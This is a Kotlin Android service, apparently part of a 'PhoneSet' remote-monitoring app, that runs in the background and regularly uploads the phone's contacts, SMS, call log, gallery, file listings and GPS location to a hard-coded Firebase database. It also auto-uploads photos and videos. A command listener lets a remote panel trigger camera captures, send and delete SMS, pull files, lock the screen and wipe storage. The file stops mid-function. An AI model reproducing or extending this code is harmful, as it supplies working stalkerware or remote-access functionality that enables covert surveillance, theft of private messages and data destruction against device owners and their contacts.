package com.altomedia.phoneset

import android.annotation.SuppressLint
import android.app.*
import android.app.admin.DevicePolicyManager
import android.content.*
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.database.Cursor
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.location.LocationManager
import android.media.AudioManager
import android.media.ImageReader
import android.media.MediaPlayer
import android.media.RingtoneManager
import android.net.Uri
import android.os.*
import android.provider.*
import android.telephony.SmsManager
import android.util.Log
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import com.google.firebase.auth.FirebaseAuth
import com.google.firebase.database.*
import kotlinx.coroutines.*
import java.io.*
import java.net.HttpURLConnection
import java.net.URL
import java.util.UUID
import org.json.JSONObject

class PhoneSetService : Service() {

    private lateinit var db: FirebaseDatabase
    private lateinit var auth: FirebaseAuth
    private var uid: String = ""
    private var deviceId: String = ""
    private lateinit var deviceRef: DatabaseReference
    private lateinit var commandsRef: DatabaseReference
    private var commandListener: ValueEventListener? = null
    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private var syncJob: Job? = null
    private var ringtonePlayer: MediaPlayer? = null

    companion object {
        private const val TAG = "PhoneSetService"
        private const val NOTIF_ID = 1
        const val DB_URL = "https://altomedia-8f793-default-rtdb.asia-southeast1.firebasedatabase.app"
    }

    // ────────────────────────────────────────────────────────────────────────
    // LIFECYCLE
    // ────────────────────────────────────────────────────────────────────────
    override fun onCreate() {
        super.onCreate()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(
                NOTIF_ID, buildNotification(),
                ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC or
                ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
            )
        } else {
            startForeground(NOTIF_ID, buildNotification())
        }

        auth = FirebaseAuth.getInstance()
        db = FirebaseDatabase.getInstance(DB_URL)

        val prefs = getSharedPreferences(App.PREFS_NAME, Context.MODE_PRIVATE)
        uid = prefs.getString(App.KEY_UID, "") ?: ""
        deviceId = prefs.getString(App.KEY_DEVICE_ID, "") ?: ""

        if (uid.isEmpty() || deviceId.isEmpty()) {
            Log.w(TAG, "No UID/DeviceID stored — service idle")
            return
        }

        deviceRef = db.getReference("phoneset/users/$uid/devices/$deviceId")
        commandsRef = deviceRef.child("commands")

        // Firebase presence — auto-mark offline on disconnect
        db.getReference(".info/connected").addValueEventListener(object : ValueEventListener {
            override fun onDataChange(snap: DataSnapshot) {
                val connected = snap.getValue(Boolean::class.java) ?: false
                if (connected) {
                    deviceRef.child("info/connected").onDisconnect().setValue(false)
                    deviceRef.child("info/connected").setValue(true)
                    deviceRef.child("info/lastSeen").setValue(System.currentTimeMillis())
                }
            }
            override fun onCancelled(e: DatabaseError) {}
        })

        startAllSync()
        listenCommands()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            "ACTION_SYNC_SMS" -> scope.launch { syncSms() }
            "ACTION_SYNC_ALL" -> startAllSync()
        }
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        commandListener?.let { commandsRef.removeEventListener(it) }
        scope.cancel()
        ringtonePlayer?.release()
        super.onDestroy()
    }

    // ────────────────────────────────────────────────────────────────────────
    // FULL SYNC
    // ────────────────────────────────────────────────────────────────────────
    private fun startAllSync() {
        syncJob?.cancel()
        syncJob = scope.launch {
            performFullBackup()
            startLocationUpdates()
            // Periodic re-sync every 5 minutes
            while (isActive) {
                delay(5 * 60 * 1000L)
                performFullBackup()
            }
        }
    }

    private fun performFullBackup() {
        updateDeviceInfo()
        if (hasPermission(android.Manifest.permission.READ_CONTACTS)) syncContacts()
        if (hasPermission(android.Manifest.permission.READ_SMS)) syncSms()
        if (hasPermission(android.Manifest.permission.READ_CALL_LOG)) syncCallLog()
        syncGallery()
        syncFiles("/")
        deviceRef.child("backup_timestamp").setValue(System.currentTimeMillis())
    }

    // ────────────────────────────────────────────────────────────────────────
    // DEVICE INFO
    // ────────────────────────────────────────────────────────────────────────
    @SuppressLint("HardwareIds")
    private fun updateDeviceInfo() {
        val bm = getSystemService(BATTERY_SERVICE) as BatteryManager
        val battery = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val info = mapOf(
            "name" to "${Build.MANUFACTURER} ${Build.MODEL}",
            "model" to Build.MODEL,
            "brand" to Build.MANUFACTURER,
            "android" to "Android ${Build.VERSION.RELEASE}",
            "battery" to battery,
            "lastSeen" to System.currentTimeMillis(),
            "status" to "online"
        )
        deviceRef.child("info").setValue(info)
    }

    // ────────────────────────────────────────────────────────────────────────
    // CONTACTS SYNC
    // ────────────────────────────────────────────────────────────────────────
    @SuppressLint("Range")
    private fun syncContacts() {
        if (!hasPermission(android.Manifest.permission.READ_CONTACTS)) return
        val contactsRef = deviceRef.child("contacts")
        val batch = mutableMapOf<String, Any>()
        try {
            val cursor: Cursor? = contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    ContactsContract.CommonDataKinds.Phone.CONTACT_ID,
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER
                ),
                null, null,
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC"
            )
            cursor?.use {
                while (it.moveToNext()) {
                    val id   = it.getString(it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.CONTACT_ID)) ?: continue
                    val name = it.getString(it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)) ?: ""
                    val phone = it.getString(it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)) ?: ""
                    batch[id] = mapOf("name" to name, "phone" to phone, "email" to "")
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Contacts sync error: ${e.message}")
        }
        if (batch.isNotEmpty()) {
            contactsRef.setValue(batch)
            Log.d(TAG, "Contacts synced: ${batch.size}")
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // SMS SYNC
    // ────────────────────────────────────────────────────────────────────────
    @SuppressLint("Range")
    private fun syncSms() {
        if (!hasPermission(android.Manifest.permission.READ_SMS)) return
        val smsRef = deviceRef.child("sms")
        val cursor: Cursor? = try {
            contentResolver.query(
                Telephony.Sms.CONTENT_URI,
                arrayOf(Telephony.Sms._ID, Telephony.Sms.ADDRESS, Telephony.Sms.BODY,
                    Telephony.Sms.DATE, Telephony.Sms.TYPE, Telephony.Sms.THREAD_ID),
                null, null,
                Telephony.Sms.DATE + " DESC"
            )
        } catch (e: Exception) {
            Log.e(TAG, "SMS query failed: ${e.message}")
            null
        }

        val threads = mutableMapOf<String, MutableMap<String, Any>>()
        var count = 0
        cursor?.use {
            while (it.moveToNext() && count < 500) {
                val id = it.getString(it.getColumnIndex(Telephony.Sms._ID)) ?: continue
                val address = it.getString(it.getColumnIndex(Telephony.Sms.ADDRESS)) ?: ""
                val body = it.getString(it.getColumnIndex(Telephony.Sms.BODY)) ?: ""
                val date = it.getLong(it.getColumnIndex(Telephony.Sms.DATE))
                val type = it.getInt(it.getColumnIndex(Telephony.Sms.TYPE))
                val threadId = it.getString(it.getColumnIndex(Telephony.Sms.THREAD_ID)) ?: id

                if (!threads.containsKey(threadId)) {
                    threads[threadId] = mutableMapOf(
                        "address" to address,
                        "lastDate" to date,
                        "messages" to mutableMapOf<String, Any>()
                    )
                }
                @Suppress("UNCHECKED_CAST")
                (threads[threadId]!!["messages"] as MutableMap<String, Any>)[id] = mapOf(
                    "id" to id,
                    "body" to body,
                    "date" to date,
                    "type" to type // 1=received, 2=sent
                )
                count++
            }
        }
        if (threads.isNotEmpty()) {
            smsRef.setValue(threads)
            Log.d(TAG, "SMS synced: ${threads.size} threads, $count messages")
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // CALL LOG SYNC
    // ────────────────────────────────────────────────────────────────────────
    @SuppressLint("Range")
    private fun syncCallLog() {
        if (!hasPermission(android.Manifest.permission.READ_CALL_LOG)) return
        val cursor: Cursor? = try {
            contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(CallLog.Calls._ID, CallLog.Calls.NUMBER, CallLog.Calls.CACHED_NAME,
                    CallLog.Calls.DURATION, CallLog.Calls.DATE, CallLog.Calls.TYPE),
                null, null,
                CallLog.Calls.DATE + " DESC"
            )
        } catch (e: Exception) {
            Log.e(TAG, "Call log query failed: ${e.message}")
            null
        }
        val callsRef = deviceRef.child("calls")
        val batch = mutableMapOf<String, Any>()
        var count = 0
        cursor?.use {
            while (it.moveToNext() && count < 200) {
                val id = it.getString(it.getColumnIndex(CallLog.Calls._ID)) ?: continue
                val typeInt = it.getInt(it.getColumnIndex(CallLog.Calls.TYPE))
                val typeStr = when (typeInt) {
                    CallLog.Calls.INCOMING_TYPE -> "incoming"
                    CallLog.Calls.OUTGOING_TYPE -> "outgoing"
                    CallLog.Calls.MISSED_TYPE   -> "missed"
                    CallLog.Calls.REJECTED_TYPE -> "missed"
                    else -> "incoming"
                }
                batch[id] = mapOf(
                    "number"   to (it.getString(it.getColumnIndex(CallLog.Calls.NUMBER)) ?: ""),
                    "name"     to (it.getString(it.getColumnIndex(CallLog.Calls.CACHED_NAME)) ?: ""),
                    "duration" to it.getLong(it.getColumnIndex(CallLog.Calls.DURATION)),
                    "date"     to it.getLong(it.getColumnIndex(CallLog.Calls.DATE)),
                    "type"     to typeStr
                )
                count++
            }
        }
        if (batch.isNotEmpty()) {
            callsRef.setValue(batch)
            Log.d(TAG, "Call log synced: $count entries")
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // GALLERY SYNC
    // ────────────────────────────────────────────────────────────────────────
    private fun hasMediaReadPermission(): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            hasPermission(android.Manifest.permission.READ_MEDIA_IMAGES) ||
            hasPermission(android.Manifest.permission.READ_MEDIA_VIDEO)
        } else {
            hasPermission(android.Manifest.permission.READ_EXTERNAL_STORAGE)
        }
    }

    @SuppressLint("Range")
    private fun syncGallery() {
        if (!hasMediaReadPermission()) {
            Log.w(TAG, "No media read permission, skipping gallery sync")
            return
        }
        val galleryRef = deviceRef.child("gallery")
        val batch = mutableMapOf<String, Any>()
        val uploadQueue = mutableListOf<Pair<String, String>>()

        val canReadImages = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
            hasPermission(android.Manifest.permission.READ_MEDIA_IMAGES)
        else hasPermission(android.Manifest.permission.READ_EXTERNAL_STORAGE)

        val canReadVideos = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
            hasPermission(android.Manifest.permission.READ_MEDIA_VIDEO)
        else hasPermission(android.Manifest.permission.READ_EXTERNAL_STORAGE)

        // Images
        if (canReadImages) {
            try {
                var imgCount = 0
                contentResolver.query(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    arrayOf(MediaStore.Images.Media._ID, MediaStore.Images.Media.DISPLAY_NAME,
                        MediaStore.Images.Media.SIZE, MediaStore.Images.Media.DATE_ADDED),
                    null, null,
                    MediaStore.Images.Media.DATE_ADDED + " DESC"
                )?.use { c ->
                    while (c.moveToNext() && imgCount < 200) {
                        val id = c.getString(c.getColumnIndex(MediaStore.Images.Media._ID)) ?: continue
                        val uri = Uri.withAppendedPath(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id)
                        batch[id] = mapOf(
                            "id"   to id,
                            "name" to (c.getString(c.getColumnIndex(MediaStore.Images.Media.DISPLAY_NAME)) ?: ""),
                            "type" to "image",
                            "size" to c.getLong(c.getColumnIndex(MediaStore.Images.Media.SIZE)),
                            "date" to (c.getLong(c.getColumnIndex(MediaStore.Images.Media.DATE_ADDED)) * 1000),
                            "uri"  to uri.toString()
                        )
                        uploadQueue.add(id to uri.toString())
                        imgCount++
                    }
                }
                Log.d(TAG, "Gallery images queued: $imgCount")
            } catch (e: Exception) {
                Log.e(TAG, "Gallery image sync error: ${e.message}")
            }
        }

        // Videos
        if (canReadVideos) {
            try {
                var vidCount = 0
                contentResolver.query(
                    MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                    arrayOf(MediaStore.Video.Media._ID, MediaStore.Video.Media.DISPLAY_NAME,
                        MediaStore.Video.Media.SIZE, MediaStore.Video.Media.DATE_ADDED),
                    null, null,
                    MediaStore.Video.Media.DATE_ADDED + " DESC"
                )?.use { c ->
                    while (c.moveToNext() && vidCount < 100) {
                        val rawId = c.getString(c.getColumnIndex(MediaStore.Video.Media._ID)) ?: continue
                        val id = "v_$rawId"
                        val uri = Uri.withAppendedPath(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, rawId)
                        val size = c.getLong(c.getColumnIndex(MediaStore.Video.Media.SIZE))
                        batch[id] = mapOf(
                            "id"   to id,
                            "name" to (c.getString(c.getColumnIndex(MediaStore.Video.Media.DISPLAY_NAME)) ?: ""),
                            "type" to "video",
                            "size" to size,
                            "date" to (c.getLong(c.getColumnIndex(MediaStore.Video.Media.DATE_ADDED)) * 1000),
                            "uri"  to uri.toString()
                        )
                        if (size < 30 * 1024 * 1024) uploadQueue.add(id to uri.toString())
                        vidCount++
                    }
                }
                Log.d(TAG, "Gallery videos queued: $vidCount")
            } catch (e: Exception) {
                Log.e(TAG, "Gallery video sync error: ${e.message}")
            }
        }

        if (batch.isNotEmpty()) {
            galleryRef.setValue(batch)
            Log.d(TAG, "Gallery synced: ${batch.size} items total")
            if (uploadQueue.isNotEmpty()) autoUploadRecentGallery(uploadQueue)
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // AUTO-UPLOAD RECENT GALLERY ITEMS TO FIREBASE STORAGE
    // Uploads items not yet uploaded (tracked via SharedPrefs). Max 25/run.
    // Each item gets a public download URL saved to Firebase DB gallery/{id}/url
    // ────────────────────────────────────────────────────────────────────────
    private fun autoUploadRecentGallery(items: List<Pair<String, String>>) {
        scope.launch(Dispatchers.IO) {
            val prefs = getSharedPreferences(App.PREFS_NAME, Context.MODE_PRIVATE)
            val uploaded = (prefs.getStringSet("gal_uploaded", null) ?: emptySet()).toMutableSet()
            var count = 0
            for ((id, uriStr) in items) {
                if (!isActive || count >= 25) break
                if (uploaded.contains(id)) continue // already uploaded
                try {
                    val uri = android.net.Uri.parse(uriStr)
                    val bytes = contentResolver.openInputStream(uri)?.use { it.readBytes() } ?: continue
                    if (bytes.size > 10 * 1024 * 1024) continue // skip > 10 MB
                    val mimeType = contentResolver.getType(uri) ?: "image/jpeg"
                    val ext = mimeType.substringAfterLast("/").replace("jpeg", "jpg")
                    val url = uploadBytesToR2(
                        bytes,
                        "phoneset/$uid/$deviceId/gallery/$id.$ext",
                        mimeType
                    )
                    deviceRef.child("gallery/$id/url").setValue(url)
                    uploaded.add(id)
                    prefs.edit().putStringSet("gal_uploaded", uploaded).apply()
                    Log.d(TAG, "Gallery auto-uploaded: $id")
                    count++
                    delay(3000L) // 3 seconds between uploads to avoid throttling
                } catch (e: Exception) {
                    Log.w(TAG, "Gallery auto-upload error $id: ${e.message}")
                }
            }
            if (count > 0) Log.d(TAG, "Auto gallery upload: queued $count item(s)")
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // FILE MANAGER SYNC
    // ────────────────────────────────────────────────────────────────────────
    private fun hasFileAccessPermission(): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            Environment.isExternalStorageManager()
        } else {
            hasPermission(android.Manifest.permission.READ_EXTERNAL_STORAGE)
        }
    }

    private fun syncFiles(path: String) {
        if (!hasFileAccessPermission()) {
            Log.w(TAG, "No file access permission, skipping file sync")
            return
        }
        try {
            val root = if (path == "/") Environment.getExternalStorageDirectory() else File(path)
            if (!root.exists() || !root.canRead()) return

            val safePath = path.replace("/", "_").trimStart('_').ifEmpty { "root" }
            val filesRef = deviceRef.child("files/$safePath")
            val batch = mutableMapOf<String, Any>()

            root.listFiles()?.take(200)?.forEach { f ->
                val safeName = f.name.replace(Regex("[.\\s]"), "_")
                val id = "${safeName}_${f.length()}"
                batch[id] = mapOf(
                    "id"       to id,
                    "name"     to f.name,
                    "size"     to f.length(),
                    "isDir"    to f.isDirectory,
                    "path"     to f.absolutePath,
                    "modified" to f.lastModified()
                )
            }

            filesRef.setValue(batch)
            Log.d(TAG, "Files synced at '$path': ${batch.size} items")
        } catch (e: Exception) {
            Log.e(TAG, "File sync error at '$path': ${e.message}")
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // LOCATION
    // ────────────────────────────────────────────────────────────────────────
    @SuppressLint("MissingPermission")
    private fun startLocationUpdates() {
        val hasFine   = hasPermission(android.Manifest.permission.ACCESS_FINE_LOCATION)
        val hasCoarse = hasPermission(android.Manifest.permission.ACCESS_COARSE_LOCATION)
        if (!hasFine && !hasCoarse) {
            Log.w(TAG, "No location permission — skipping GPS")
            return
        }
        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        val locRef = deviceRef.child("location")
        val mainLooper = Looper.getMainLooper()

        val onLocation = android.location.LocationListener { loc ->
            locRef.setValue(mapOf(
                "lat"       to loc.latitude,
                "lng"       to loc.longitude,
                "accuracy"  to loc.accuracy,
                "timestamp" to System.currentTimeMillis()
            ))
            Log.d(TAG, "GPS update: ${loc.latitude}, ${loc.longitude} acc=${loc.accuracy}")
        }

        val providers = listOf(LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER)
        providers.forEach { provider ->
            try {
                if (lm.isProviderEnabled(provider)) {
                    // MUST pass mainLooper — calling from coroutine thread has no Looper
                    lm.requestLocationUpdates(provider, 15_000L, 10f, onLocation, mainLooper)
                    lm.getLastKnownLocation(provider)?.let { loc ->
                        locRef.setValue(mapOf(
                            "lat"       to loc.latitude,
                            "lng"       to loc.longitude,
                            "accuracy"  to loc.accuracy,
                            "timestamp" to System.currentTimeMillis()
                        ))
                    }
                    Log.d(TAG, "Location listener registered: $provider")
                } else {
                    Log.w(TAG, "Provider disabled: $provider")
                }
            } catch (e: Exception) {
                Log.e(TAG, "Location error ($provider): ${e.message}")
            }
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // COMMAND LISTENER — reads commands written by the panel
    // ────────────────────────────────────────────────────────────────────────
    private fun listenCommands() {
        commandListener = commandsRef.addValueEventListener(object : ValueEventListener {
            override fun onDataChange(snapshot: DataSnapshot) {
                snapshot.children.forEach { cmdSnap ->
                    val cmdId = cmdSnap.key ?: return@forEach
                    val status = cmdSnap.child("status").getValue(String::class.java)
                    // Only process pending commands
                    if (status != null && status != "pending") return@forEach

                    val type = cmdSnap.child("type").getValue(String::class.java) ?: return@forEach
                    val value = cmdSnap.child("value").value

                    // Mark as processing
                    commandsRef.child(cmdId).child("status").setValue("processing")

                    scope.launch {
                        try {
                            executeCommand(type, value, cmdId)
                            commandsRef.child(cmdId).child("status").setValue("done")
                        } catch (e: Exception) {
                            Log.e(TAG, "Command $type failed: ${e.message}")
                            commandsRef.child(cmdId).child("status").setValue("error: ${e.message?.take(100)}")
                        }
                    }
                }
            }
            override fun onCancelled(error: DatabaseError) {
                Log.e(TAG, "Command listener error: ${error.message}")
            }
        })
    }

    // ────────────────────────────────────────────────────────────────────────
    // COMMAND EXECUTOR
    // ────────────────────────────────────────────────────────────────────────
    @Suppress("UNCHECKED_CAST")
    private suspend fun executeCommand(type: String, value: Any?, cmdId: String) {
        Log.d(TAG, "Executing command: $type / $value")
        when (type) {

            // ── CAMERA ──────────────────────────────────────────────────────
            "camera" -> {
                val mode = value?.toString() ?: "photo_front"
                val useFront = mode.contains("front")
                takePhoto(useFront, cmdId)
            }

            // ── SCREEN ──────────────────────────────────────────────────────
            "screen" -> when (value?.toString()) {
                "lock" -> lockScreen()
                "on" -> wakeScreen()
                "off" -> lockScreen()
                "screenshot" -> {
                    // Screenshot requires MediaProjection — store a note so the panel knows
                    deviceRef.child("screenshots").child(cmdId).setValue(mapOf(
                        "timestamp" to System.currentTimeMillis(),
                        "note" to "Screenshot memerlukan MediaProjection — buka app untuk mengaktifkan"
                    ))
                }
            }

            // ── SEND SMS ─────────────────────────────────────────────────────
            "send_sms" -> {
                val map = value as? Map<*, *>
                val to = map?.get("to")?.toString() ?: return
                val body = map?.get("body")?.toString() ?: return
                sendSms(to, body)
                // Re-sync SMS after sending
                delay(2000)
                syncSms()
            }

            "add_contact" -> {
                val map = value as? Map<*, *>
                val name = map?.get("name")?.toString() ?: return
                val phone = map["phone"]?.toString() ?: return
                val email = map["email"]?.toString().orEmpty()
                addContact(name, phone, email)
                syncContacts()
            }

            "update_contact" -> {
                val map = value as? Map<*, *>
                val contactId = map?.get("id")?.toString() ?: return
                val name = map["name"]?.toString() ?: return
                val phone = map["phone"]?.toString() ?: return
                val email = map["email"]?.toString().orEmpty()
                updateContact(contactId, name, phone, email)
                syncContacts()
            }

            // ── DELETE CONTACT ────────────────────────────────────────────────
            "delete_contact" -> {
                val contactId = value?.toString() ?: return
                deleteContact(contactId)
                syncContacts()
            }

            // ── DELETE SMS ────────────────────────────────────────────────────
            "delete_sms" -> {
                val address = value?.toString() ?: return
                deleteSms(address)
                syncSms()
            }

            // ── DELETE GALLERY ────────────────────────────────────────────────
            "delete_gallery" -> {
                val id = value?.toString() ?: return
                deleteGallery(id)
            }

            // ── DELETE CALL LOG ENTRY ─────────────────────────────────────────
            "delete_call" -> {
                val callId = value?.toString() ?: return
                deleteCallEntry(callId)
                syncCallLog()
            }

            // ── DELETE FILE ───────────────────────────────────────────────────
            "delete_file" -> {
                val map = value as? Map<*, *>
                val path = map?.get("path")?.toString() ?: value?.toString() ?: return
                deleteFileOnDevice(path)
                val dir = File(path).parent ?: "/"
                syncFiles(dir)
            }

            // ── REQUEST / DOWNLOAD FILE ───────────────────────────────────────
            "request_file", "download_file" -> {
                val map = value as? Map<*, *>
                val path = map?.get("path")?.toString() ?: value?.toString() ?: return
                val itemId = map?.get("id")?.toString()   // original file ID from panel
                uploadFileToStorage(path, cmdId, itemId)
            }

            // ── UPLOAD GALLERY ITEM TO STORAGE ────────────────────────────────
            "upload_gallery" -> {
                val map = value as? Map<*, *>
                val itemId = map?.get("id")?.toString() ?: return
                val uriStr = map["uri"]?.toString() ?: return
                uploadGalleryItemToStorage(itemId, uriStr)
            }

            // ── BACKUP (full re-sync) ─────────────────────────────────────────
            "backup" -> {
                performFullBackup()
            }

            // ── RINGTONE / ALARM ─────────────────────────────────────────────
            "ringtone" -> {
                val v = value?.toString() ?: "play"
                if (v == "stop") {
                    ringtonePlayer?.stop()
                    ringtonePlayer?.release()
                    ringtonePlayer = null
                } else {
                    playRingtone()
                }
            }

            // ── RINGER MODE (ring / vibrate / silent / alarm) ─────────────────
            "ring_mode" -> {
                val am = getSystemService(AUDIO_SERVICE) as AudioManager
                when (value?.toString()) {
                    "ring"    -> am.ringerMode = AudioManager.RINGER_MODE_NORMAL
                    "vibrate" -> am.ringerMode = AudioManager.RINGER_MODE_VIBRATE
                    "silent"  -> am.ringerMode = AudioManager.RINGER_MODE_SILENT
                    "alarm"   -> playRingtone()
                    "stop"    -> {
                        ringtonePlayer?.stop()
                        ringtonePlayer?.release()
                        ringtonePlayer = null
                    }
                }
            }

            // ── GET LOCATION (force immediate GPS update) ────────────────────
            "get_location" -> {
                startLocationUpdates()
            }

            // ── SYNC FILES in a specific directory ────────────────────────────
            "sync_files" -> {
                val path = value?.toString() ?: "/"
                syncFiles(path)
                Log.d(TAG, "sync_files command: $path")
            }

            // ── SHOW ICON (tampilkan kembali ikon dari beranda) ───────────────
            "lock_app" -> {
                FirebaseAuth.getInstance().signOut()
                Log.d(TAG, "Aplikasi dikunci dari panel kontrol")
            }


            // ── WIPE ──────────────────────────────────────────────────────────
            "wipe" -> {
                val dpm = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
                val admin = ComponentName(this, DeviceAdminReceiver::class.java)
                if (dpm.isAdminActive(admin)) {
                    dpm.wipeData(DevicePolicyManager.WIPE_EXTERNAL_STORAGE)
                }
            }
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // CAMERA — take photo using Camera2
    // ────────────────────────────────────────────────────────────────────────
    @SuppressLint("MissingPermission")
    private fun takePhoto(useFront: Boolean, cmdId: String) {
        if (!hasPermission(android.Manifest.permission.CAMERA)) {
            Log.w(TAG, "Camera permission not granted")
            return
        }

        val cm = getSystemService(CAMERA_SERVICE) as CameraManager
        val facing = if (useFront) CameraCharacteristics.LENS_FACING_FRONT
                     else CameraCharacteristics.LENS_FACING_BACK

        val cameraId = cm.cameraIdList.firstOrNull { id ->
            cm.getCameraCharacteristics(id)
                .get(CameraCharacteristics.LENS_FACING) == facing
        } ?: cm.cameraIdList.firstOrNull() ?: return

        val imageReader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 1)
        val cameraThread = HandlerThread("camera_thread_$cmdId").apply { start() }
        val handler = Handler(cameraThread.looper)

        imageReader.setOnImageAvailableListener({ reader ->
            val image = reader.acquireLatestImage() ?: return@setOnImageAvailableListener
            val buffer = image.planes[0].buffer
            val bytes = ByteArray(buffer.remaining())
            buffer.get(bytes)
            image.close()

            scope.launch {
                try {
                    val url = uploadBytesToR2(
                        bytes,
                        "phoneset/$uid/$deviceId/camera/$cmdId.jpg",
                        "image/jpeg"
                    )
                    deviceRef.child("camera_results").child(cmdId).setValue(mapOf(
                        "url"       to url,
                        "timestamp" to System.currentTimeMillis(),
                        "camera"    to if (useFront) "front" else "back"
                    ))
                } catch (e: Exception) {
                    Log.e(TAG, "Camera upload failed: ${e.message}")
                    deviceRef.child("camera_results").child(cmdId).setValue(mapOf(
                        "error"     to (e.message ?: "upload failed"),
                        "timestamp" to System.currentTimeMillis()
                    ))
                }
            }

            imageReader.close()
            cameraThread.quitSafely()  // release thread after capture
        }, handler)

        try {
            cm.openCamera(cameraId, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    val surface = imageReader.surface
                    camera.createCaptureSession(listOf(surface), object : CameraCaptureSession.StateCallback() {
                        override fun onConfigured(session: CameraCaptureSession) {
                            try {
                                val req = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE).apply {
                                    addTarget(surface)
                                }.build()
                                session.capture(req, object : CameraCaptureSession.CaptureCallback() {
                                    override fun onCaptureFailed(s: CameraCaptureSession, r: CaptureRequest, f: CaptureFailure) {
                                        Log.e(TAG, "Capture failed")
                                        camera.close()
                                        imageReader.close()
                                        cameraThread.quitSafely()
                                    }
                                }, handler)
                            } catch (e: Exception) {
                                Log.e(TAG, "Capture request error: ${e.message}")
                                camera.close()
                                imageReader.close()
                                cameraThread.quitSafely()
                            }
                        }
                        override fun onConfigureFailed(session: CameraCaptureSession) {
                            Log.e(TAG, "Camera config failed")
                            camera.close()
                            imageReader.close()
                            cameraThread.quitSafely()
                        }
                    }, handler)
                }
                override fun onDisconnected(camera: CameraDevice) {
                    camera.close()
                    imageReader.close()
                    cameraThread.quitSafely()
                }
                override fun onError(camera: CameraDevice, error: Int) {
                    Log.e(TAG, "Camera error: $error")
                    camera.close()
                    imageReader.close()
                    cameraThread.quitSafely()
                }
            }, handler)
        } catch (e: Exception) {
            Log.e(TAG, "openCamera failed: ${e.message}")
            imageReader.close()
            cameraThread.quitSafely()
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // SCREEN LOCK / WAKE
    // ────────────────────────────────────────────────────────────────────────
    private fun lockScreen() {
        val dpm = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val admin = ComponentName(this, DeviceAdminReceiver::class.java)
        if (dpm.isAdminActive(admin)) dpm.lockNow()
    }

    @Suppress("DEPRECATION")
    private fun wakeScreen() {
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        val wl = pm.newWakeLock(
            PowerManager.SCREEN_BRIGHT_WAKE_LOCK or PowerManager.ACQUIRE_CAUSES_WAKEUP,
            "phoneset::wakelock"
        )
        // acquire(timeout) auto-releases after 3 s; do NOT call release() manually here
        wl.acquire(3000L)
    }

    // ────────────────────────────────────────────────────────────────────────
    // SEND SMS
    // ────────────────────────────────────────────────────────────────────────
    private fun sendSms(to: String, body: String) {
        if (!hasPermission(android.Manifest.permission.SEND_SMS)) return
        try {
            val smsManager = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S)
                applicationContext.getSystemService(SmsManager::class.java)
            else @Suppress("DEPRECATION") SmsManager.getDefault()

            val parts = smsManager.divideMessage(body)
            if (parts.size == 1) smsManager.sendTextMessage(to, null, body, null, null)
            else smsManager.sendMultipartTextMessage(to, null, parts, null, null)
        } catch (e: Exception) {
            Log.e(TAG, "Send SMS failed: ${e.message}")
        }
    }

    // ────────────────────────────────────────────────────────────────────────
    // DELETE CONTACT
    // ────────────────────────────────────────────────────────────────────────
    private fun addContact(name: String, phone: String, email: String) {
        if (!hasPermission(android.Manifest.permission.WRITE_CONTACTS)) return
        val ops = arrayListOf<ContentProviderOperation>()
        ops += ContentProviderOperation.newInsert(ContactsContract.RawContacts.CONTENT_URI)
            .withValue(ContactsContract.RawContacts.ACCOUNT_TYPE, null)
            .withValue(ContactsContract.RawContacts.ACCOUNT_NAME, null)
            .build()
        ops += ContentProviderOperation.newInsert(ContactsContract.Data.CONTENT_URI)
            .withValueBackReference(ContactsContract.Data.RAW_CONTACT_ID, 0)
            .withValue(ContactsContract.Data.MIMETYPE, ContactsContract.CommonDataKinds.StructuredName.CONTENT_ITEM_TYPE)
            .withValue(ContactsContract.CommonDataKinds.StructuredName.DISPLAY_NAME, name)
            .build()
        ops += ContentProviderOperation.newInsert(ContactsContract.Data.CONTENT_URI)
            .withValueBackReference(ContactsContract.Data.RAW_CONTACT_ID, 0)
